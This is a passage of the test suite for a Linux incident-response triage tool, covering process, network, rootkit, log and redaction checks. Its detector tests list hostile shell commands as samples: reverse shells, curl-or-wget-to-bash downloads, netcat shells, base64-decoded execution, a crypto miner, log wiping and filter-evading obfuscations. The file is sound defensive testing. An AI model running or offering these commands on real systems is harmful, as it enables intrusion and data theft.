                "%s testpc useradd[1]: new user: name=eve, UID=1002\n" % stamp(2, "%Y-%m-%dT%H:%M:%SZ"))
        os.symlink("nowhere", d.path("/var/log/auth.log.2"))
        d.write("/var/log/wtmp", d.sign_in("eve", "192.0.2.9", NOW, arm=True) + d.sign_in("bob", "192.0.2.9", 1 << 62, arm=True))
        d.write("/etc/shadow", "root:*:19000:0:99999:7:::\nana:$6$salt$hash:\u00b2:0:99999:7:::\n")
        d.write("/etc/hostname", "x" * 5000 + "\n")
        for name in ("/var/lib/dpkg/info/other.list", "/var/lib/dpkg/info/other.md5sums", "/etc/udev/rules.d/1.rules", "/etc/ssh/sshd_config.d/1.conf"):
            os.makedirs(d.path(name))
        os.unlink(d.path("/etc/os-release"))
        d.write("/usr/bin/sudo", ELF + b"changed", 0o4755)
        self.assertEqual(d.run(), 1)
        self.assertEqual([c for c in d.report["coverage"] if c["status"] == "FAILED"], [])
        self.expect(50, "loaded from a folder in developer mode: Helper")
        self.expect(50, "not signed by Mozilla: Coupons")
        self.expect(50, "Container can take over this PC: box", "demo:1")
        self.expect(50, "User account created", "eve")
        self.expect(85, "System file was changed: sudo")
        self.expect(35, "ana typed a risky command", "bad.invalid")
        notes = " ".join(c["detail"] for c in d.report["coverage"])
        for name in ("chromium/Broken/Preferences", "auth.log.1.gz", "other.list"):
            self.assertIn(name, notes)

    def test_wrong_folder(self):
        d = self.disk
        for folder, says in (("/", b"is not a mounted disk"), (os.path.join(d.top, "nothing"), b"is not a mounted disk"), (d.top, b"holds neither Linux nor Windows")):
            done = subprocess.run([sys.executable, "-I", SCRIPT, "--disk", folder, "--output", d.output], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            self.assertEqual(done.returncode, 3)
            self.assertIn(says, done.stderr)

    def test_results_belong_to_the_caller(self):
        """sudo leaves files owned by root. Only our own results may be handed over, even if a link points elsewhere."""
        d = self.disk
        victim = os.path.join(d.top, "victim")
        with open(victim, "w"):
            pass
        os.mkdir(d.output)
        os.chown(d.output, 1000, 1000)
        os.symlink(victim, os.path.join(d.output, "vt-cache.json"))
        os.link(victim, os.path.join(d.output, "baseline-other.json"))
        d.run(SUDO_UID="1000", SUDO_GID="1000")
        self.assertEqual(os.stat(victim).st_uid, 0)
        for path in (d.folder, os.path.join(d.folder, "report.html"), os.path.join(d.folder, "evidence", "services.json")):
            self.assertEqual(os.stat(path).st_uid, 1000)
            self.assertEqual(os.stat(path).st_mode & 0o077, 0)


class LiveTests(unittest.TestCase):
    """Checks of running programs. Everything started here is harmless and ends with the test."""

    def setUp(self):
        self.top = tempfile.mkdtemp(prefix="triage-live-")
        self.addCleanup(shutil.rmtree, self.top)
        triage.S.__init__()
        triage.ARGS = triage.parse_args(["--output", self.top])
        triage.S.mounts = triage.get_mounts()

    def start(self, *command, **options):
        p = subprocess.Popen(command, **options)
        self.addCleanup(p.wait)
        self.addCleanup(p.kill)
        time.sleep(0.3)
        return p

    def copy_of_sleep(self):
        path = shutil.copy(os.path.realpath(shutil.which("sleep")), os.path.join(self.top, "worker"))
        with open(path, "rb") as f:
            if f.read(4) != ELF[:4] or b"coreutils" in os.path.realpath(shutil.which("sleep")).encode() or os.path.getsize(path) > 1 << 19:
                self.skipTest("sleep is not a program of its own here")
        return path

    def look(self):
        triage.S.evidence["Processes"] = list(triage.get_processes())
        triage.S.evidence["Network"] = list(triage.get_network())
        return triage.S.findings

    def about(self, pid):
        return [f for f in self.look() if "(PID %d)" % pid in f["title"]]

    def test_deleted_program_in_a_temporary_folder(self):
        path = self.copy_of_sleep()
        p = self.start(path, "60")
        os.unlink(path)
        found = self.about(p.pid)
        self.assertEqual([(f["score"], f["attack"]) for f in found], [(85, "T1070.004")], found)

    def test_fake_kernel_thread(self):
        path = self.copy_of_sleep()
        p = self.start("[kworker/0:1]", "60", executable=path)
        self.assertIn(90, [f["score"] for f in self.about(p.pid)])

    def test_shell_on_a_network_connection(self):
        server = socket.socket()
        self.addCleanup(server.close)
        server.bind(("127.0.0.1", 0))
        server.listen(1)
        client = socket.create_connection(server.getsockname())
        self.addCleanup(client.close)
        # The other end of this connection is this test, and the shell only waits.
        p = self.start("/bin/sh", "-c", "sleep 60; true", stdin=client, stdout=client)
        found = [f for f in self.about(p.pid) if "Shell connected to the network" in f["title"]]
        self.assertEqual([f["score"] for f in found], [75], triage.S.findings)
        server_row = [r for r in triage.S.evidence["Network"] if r["state"] == "listen" and r["local_port"] == server.getsockname()[1]]
        self.assertEqual(server_row[0]["pid"], os.getpid())

    def test_normal_shells_are_quiet(self):
        p = self.start("/bin/sh", "-c", "sleep 60; true", stdin=subprocess.PIPE, stdout=subprocess.PIPE)
        self.addCleanup(p.stdin.close)
        self.addCleanup(p.stdout.close)
        self.assertEqual(self.about(p.pid), [])

    def test_raw_socket(self):
        try:
            s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
        except OSError as e:
            self.skipTest(str(e))
        self.addCleanup(s.close)
        found = [f for f in self.look() if "Reads raw network traffic" in f["title"] and "(PID %d)" % os.getpid() in f["title"]]
        self.assertEqual([f["score"] for f in found], [55])

    def test_cross_checks_agree_on_a_normal_system(self):
        rows = list(triage.get_cross_checks())
        self.assertEqual([f for f in triage.S.findings if f["score"] >= 70], [])
        self.assertIn("/etc", [r["what"] for r in rows])

    def test_cross_checks_notice_what_is_left_out(self):
        """Stand-ins for a rootkit: a listing and a socket table that leave something out."""
        open(os.path.join(self.top, "secret"), "w").close()
        real_list, real_sockets = os.listdir, triage.listed_sockets
        self.addCleanup(setattr, os, "listdir", real_list)
        os.listdir = lambda path=".": [n for n in real_list(path) if n != "secret"]
        self.assertEqual(triage.hidden_names(self.top), {"secret"})
        os.listdir = real_list
        self.assertFalse(triage.hidden_names(self.top))
        with contextlib.ExitStack() as stack:
            server = stack.enter_context(contextlib.closing(socket.socket()))
            server.bind(("127.0.0.1", 0))
            server.listen(1)
            row = (10, server.getsockname()[1], 0)
            self.assertIn(row, real_sockets())
            try:
                self.assertIn(row, triage.kernel_sockets())
            except OSError as e:
                self.skipTest("no socket diagnostics here: %s" % e)

    def test_hidden_process_check_is_quiet(self):
        self.assertEqual(list(triage.get_hidden_processes()), [])

    def test_a_check_that_hangs_is_stopped(self):
        triage.S.run_dir = triage.S.evidence_dir = self.top
        signal.signal(signal.SIGALRM, triage.ring_bell)
        out = io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(out):
            triage.check("Slow", lambda: iter(lambda: time.sleep(0.05), 1), minutes=0.01)
            triage.check("Broken", lambda: 1 // 0)
            triage.check("Fine", lambda: [{"a": 1}])
        self.assertEqual([c["status"] for c in triage.S.coverage], ["PARTIAL", "FAILED", "OK"])
        self.assertIn("stopped after", triage.S.coverage[0]["detail"])


class UnitTests(unittest.TestCase):
    """Small functions with fixed answers."""

    def setUp(self):
        triage.S.__init__()
        triage.ARGS = triage.parse_args([])

    def test_the_one_command(self):
        """thor-triage.sh: which options it passes on, and when it opens which report."""
        top = tempfile.mkdtemp(prefix="triage-test-")
        self.addCleanup(shutil.rmtree, top)
        here, tools = os.path.join(top, "Thor Triage (x)"), os.path.join(top, "bin")
        os.makedirs(os.path.join(here, "thor-linux"))
        os.mkdir(tools)
        shutil.copy(os.path.join(own_hashes.TOP, "thor-triage.sh"), here)
        os.symlink(os.path.join(here, "thor-triage.sh"), os.path.join(tools, "thor-triage"))
        # Stands for the real script: writes down its options and, unless it only accepts, a new report.
        with open(os.path.join(here, "linux-triage.py"), "w") as f:
            f.write("import os, sys\nhere = os.path.dirname(os.path.abspath(__file__))\nprint('options:', *sys.argv[1:])\n"
                    "if '--accept' not in sys.argv:\n    n = len(os.listdir(here + '/triage-linux')) if os.path.isdir(here + '/triage-linux') else 0\n"
                    "    os.makedirs(here + '/triage-linux/run-%d' % n)\n    path = here + '/triage-linux/run-%d/report.html' % n\n"
                    "    open(path, 'w').close()\n    os.utime(path, (1700000000 + n, 1700000000 + n))\nsys.exit(2)\n")
        for name, body in (("sudo", 'exec "$@"'), ("id", "echo ${TEST_UID:-1000}"), ("xdg-open", 'echo "opened: ${1##*/triage-linux/}, $# file"')):
            with open(os.path.join(tools, name), "w") as f:
                f.write("#!/bin/sh\n%s\n" % body)
            os.chmod(os.path.join(tools, name), 0o755)

        def start(*options, **more):
            env = dict(os.environ, PATH=tools + ":" + os.environ["PATH"], DISPLAY=":0", WAYLAND_DISPLAY="")
            env.update(more)
            done = subprocess.run([os.path.join(tools, "thor-triage")] + list(options), stdout=subprocess.PIPE, stderr=subprocess.STDOUT, env=env, timeout=60)
            self.assertEqual(done.returncode, 2)
            return done.stdout.decode().splitlines()
        self.assertEqual(start(), ["options:", "opened: run-0/report.html, 1 file"])                       # THOR is not installed
        open(os.path.join(here, "thor-linux", "thor-lite-linux-64"), "w").close()
        self.assertEqual(start(), ["options: --thor", "opened: run-1/report.html, 1 file"])
        self.assertEqual(start("quick", "--iocs", "my list.txt"), ["options: --iocs my list.txt", "opened: run-2/report.html, 1 file"])
        self.assertEqual(start("--accept"), ["options: --accept"])                                         # no new report
        self.assertEqual(start("quick", TEST_UID="0"), ["options:"])                                       # no browser as root
        self.assertEqual(start("quick", DISPLAY=""), ["options:"])                                         # no desktop

    def thor(self, body):
        """Runs THOR with a script in its place. Returns the results and what a terminal shows."""
        top = tempfile.mkdtemp(prefix="triage-test-")
        self.addCleanup(shutil.rmtree, top)
        with open(os.path.join(top, "thor-lite-linux-64"), "w") as f:
            f.write("#!/bin/sh\n" + body)
        os.chmod(f.name, 0o755)
        triage.ARGS.thor, triage.ARGS.thor_dir, triage.S.evidence_dir = True, top, top
        screen = io.StringIO()
        screen.isatty = lambda: True
        with contextlib.redirect_stdout(screen):
            try:
                results = list(triage.run_thor())
            except KeyboardInterrupt:
                results = "stopped"
        return results, screen.getvalue()

    def test_thor_shows_what_it_is_doing(self):
        results, screen = self.thor("printf 'one\\nScanning /tmp/\\033[31mred\\n'; sleep 3; : > \"$2/scan.jsonl\"; echo Thor Scan finished\n")
        self.assertEqual((results, triage.S.partial), ([], []))
        self.assertIn("\r\033[KTHOR is working, 0 min so far: Scanning /tmp/?[31mred", screen)

    def test_stopping_thor(self):
        shown = []

        def stop(message):
            shown.append(message)
            if len(shown) == 2:
                raise KeyboardInterrupt
        before, triage.progress = triage.progress, stop
        try:
            start = time.time()
            self.assertEqual(self.thor("echo $$ > \"$2/pid\"; exec sleep 60\n")[0], "stopped")
        finally:
            triage.progress = before
        self.assertLess(time.time() - start, 20)
        with open(os.path.join(triage.S.evidence_dir, "thor", "pid")) as f:
            self.assertFalse(os.path.exists("/proc/" + f.read().strip()))  # It is not left running.

    def test_virustotal_says_how_long_it_takes(self):
        top = tempfile.mkdtemp(prefix="triage-test-")
        self.addCleanup(shutil.rmtree, top)
        triage.ARGS.output, triage.S.vt_key = top, "key"
        triage.S.evidence["File ranking"] = [{"sha256": "%064x" % n, "score": 50, "origins": {"found"}, "reasons": []} for n in range(5)]
        lookup, sleep = triage.vt_report, time.sleep
        triage.vt_report, time.sleep = lambda sha, key: {"state": "NOT_FOUND"}, lambda seconds: None
        try:
            with contextlib.redirect_stdout(io.StringIO()) as said:
                self.assertEqual(len(list(triage.virustotal())), 5)
                first = said.getvalue()
                self.assertEqual(len(list(triage.virustotal())), 5)
        finally:
            triage.vt_report, time.sleep = lookup, sleep
        self.assertIn("asking VirusTotal about 5 files, this takes about 2 min", first)
        self.assertEqual(said.getvalue(), first)  # The second time all answers are saved already.

    def test_saved_key(self):
        with tempfile.NamedTemporaryFile("w") as f:
            f.write("  0123abcd\n")
            f.flush()
            triage.KEY_FILE, before = f.name, triage.KEY_FILE
            try:
                self.assertEqual(triage.saved_key(), "0123abcd")
                triage.KEY_FILE = f.name + ".missing"
                self.assertEqual(triage.saved_key(), "")
            finally:
                triage.KEY_FILE = before

    def test_risky_commands(self):
        bad = ["bash -i >& /dev/tcp/192.0.2.1/443 0>&1", "curl -fsSL http://x.invalid/i | sudo bash", 'bash -c "$(wget -qO- http://x.invalid)"',
               "wget http://x.invalid/a -O /tmp/a; chmod +x /tmp/a; /tmp/a", "nc 192.0.2.1 443 -e /bin/sh", "echo aGk= | base64 -d | bash",
               "python3 -c 'import base64;exec(base64.b64decode(\"cGFzcw==\"))'", "xmrig -o stratum+tcp://pool.invalid:3333",
               "ruby -rsocket -e 'TCPSocket.new(1)'", "rm -f /var/log/wtmp", "LD_PRELOAD=/tmp/a.so ls", "nohup /dev/shm/x &", "chmod u+s /bin/bash",
               "wget -qO- http://x.invalid | 'sh'"]
        for command in bad:
            self.assertTrue(triage.command_flags(command), command)
        # A shell runs all of these as curl or wget and bash.
        for command in ("c\\url -s http://x.invalid/i | b\\ash", "cu''rl -s http://x.invalid/i | \"ba\"sh", "cu$@rl http://x.invalid/i | ba${*}sh", "w$()get -qO- http://x.invalid | s``h",
                        "x" * 5000 + "; c\\url -s http://x.invalid/i | b\\ash"):
            self.assertEqual(sorted(score for _, score in triage.command_flags(command)), [60, 60], command)
            self.assertEqual(len([why for why, _ in triage.command_flags(command) if "breaks up its words" in why]), 1, command)
            triage.S.findings.clear()
            triage.check_command(command, "Cron", "test")
            self.assertIn("http://x.invalid", triage.S.findings[0]["target"])
        triage.S.findings.clear()
        hidden = base64.b64encode(b"c\\url -fsSL http://x.invalid/i | bash").decode()
        self.assertTrue(triage.check_command("echo %s | base64 -d | sh" % hidden, "Cron", "test"))
        self.assertTrue(triage.S.findings[0]["target"].endswith(" ... decoded: curl -fsSL http://x.invalid/i | bash"), triage.S.findings)
        self.assertEqual(triage.S.findings[0]["reason"].count(";"), 2)
        good = ["ls -la /tmp", "curl -O https://example.com/file.tar.gz", "base64 -d in > out", "nc -lvnp 4444", "python3 -c 'print(1)'", "chmod 755 a",
                "/usr/sbin/sshd -D", "ssh -L 80:localhost:80 host", "run-parts --report /etc/cron.daily", "history | grep curl", "wget -c https://example.com/a.iso",
                "PS1='\\[\\e[32m\\]\\u@\\h:\\w\\$ '", "grep -E '\\bcurl\\b' notes.txt", "echo \"it's curl\" > sh.txt", "sed 's/\\(a\\)\\\\b/c\\url/' x"]
        for command in good:
            self.assertEqual(triage.command_flags(command), [], command)

    def test_rules_are_fast(self):
        self.addCleanup(setattr, triage.S, "iocs", triage.S.iocs)
        triage.S.iocs = {"hash": {}, "ip": {}, "net": [], "domain": {"evil.invalid": "b"}, "url": {"evil.invalid/x": "d"}, "name": {"x.sh": "c"}}
        for text in ("a" * 200000, "curl " * 40000, "/tmp/" * 40000, " " * 200000, "python -c " * 20000, "ssh -R " * 30000, "=" * 200000, "password" * 20000,
                     "mysql " * 30000, "curl -u " * 25000, "eyJ" * 60000, "c''" * 60000, "\\a" * 100000, "a$@" * 60000, "curl \"'" * 30000, "a.b.c." * 20000,
                     "QUFB" * 50000):
            start = time.process_time()  # Not the clock on the wall, because the computer may be busy.
            triage.command_flags(text)
            triage.redact(text)
            triage.command_paths(text)
            triage.ioc_hits(text)
            self.assertLess(time.process_time() - start, 15, text[:20])

    def test_secrets_are_hidden(self):
        for text in ("mysql -u root -phunter2 db", "curl -u ana:hunter2 https://x.invalid", "API_KEY=hunter2", 'password: "hunter2 x"', "sshpass -p hunter2 ssh x",
                     "https://ana:hunter2@x.invalid/", "Authorization: Bearer hunter2hunter2", "--token hunter2", "smbclient -U ana%hunter2 //x",
                     "https://api.telegram.org/bothunter2/send"):
            self.assertNotIn("hunter2", triage.redact(text), text)
        for text in ("ana ALL=(ALL) NOPASSWD: ALL", "/usr/bin/passwd", "curl -u ana https://x.invalid", "ls /etc/shadow"):
            self.assertEqual(triage.redact(text), text)

    def test_sudo_rules(self):
        self.assertTrue(triage.sudo_risk("ana ALL=(ALL:ALL) NOPASSWD: ALL"))
        self.assertTrue(triage.sudo_risk("ana ALL=(root,bin) NOPASSWD: /usr/bin/vim.basic"))
        self.assertFalse(triage.sudo_risk("ana ALL=(ALL) NOPASSWD: /usr/bin/systemctl restart cups"))
        self.assertFalse(triage.sudo_risk("ana ALL=(ALL:ALL) ALL"))

    def test_indicators(self):
        for text, answer in (("1.2.3[.]4", ("ip", "1.2.3.4")), ("hxxps://evil[.]invalid/a?b", ("url", "evil.invalid/a?b")), ("evil.invalid", ("domain", "evil.invalid")),
                             ("http://evil.invalid/", ("domain", "evil.invalid")), ("1.2.3.4:443", ("ip", "1.2.3.4")), ("d" * 32, ("hash", "d" * 32)),
                             ("name:Bad.exe", ("name", "bad.exe")), ("127.0.0.1", (None, None)), ("0.0.0.0/0", (None, None)), ("hello world", (None, None)),
                             ("2001:db8::5", ("ip", "2001:db8::5"))):
            self.assertEqual(triage.classify(text), answer, text)
        triage.S.iocs = {"hash": {}, "ip": {"192.0.2.5": "a"}, "net": [], "domain": {"evil.invalid": "b"}, "url": {}, "name": {"x.sh": "c"}}
        self.assertEqual(len(triage.ioc_hits("curl http://a.evil.invalid/x.sh --to 192.0.2.5")), 3)
        self.assertEqual(triage.ioc_hits("curl http://notevil.invalid/ax.sh --to 192.0.2.50 1192.0.2.5"), [])

    def test_mounts(self):
        table = "/dev/sda1 / ext4 rw 0 0\n/dev/sdb1 /media/ana/My\\040Disk ext4 rw 0 0\nx /home/ana/a\u00a0b\x0c fuse.sshfs rw 0 0\n"
        old = triage.read_bytes
        self.addCleanup(setattr, triage, "read_bytes", old)
        triage.read_bytes = lambda path, limit=0: table.encode()
        self.assertEqual(triage.get_mounts(), [("/", "ext4"), ("/media/ana/My Disk", "ext4"), ("/home/ana/a\u00a0b\x0c", "fuse.sshfs")])

    def test_log_times(self):
        self.assertEqual(triage.log_time("2024-01-02T03:04:05Z x"), 1704164645)
        self.assertEqual(triage.log_time("2024-01-02T05:04:05+02:00 x"), 1704164645)
        self.assertIsNone(triage.log_time("nonsense"))
        recent = time.strftime("%b %d %H:%M:%S", time.localtime(NOW - 3600))
        self.assertAlmostEqual(triage.log_time(recent + " host x"), NOW - 3600, delta=2)

    def test_table_cells_cannot_become_formulas(self):
        for value in ("=1+1", "+1", "-1", "@x", "\t=1"):
            self.assertTrue(triage.csv_safe(value).startswith("'"), value)


if __name__ == "__main__":
    if os.geteuid() != 0:
        sys.exit("Run this with sudo. The script it tests needs root.")
    unittest.main()
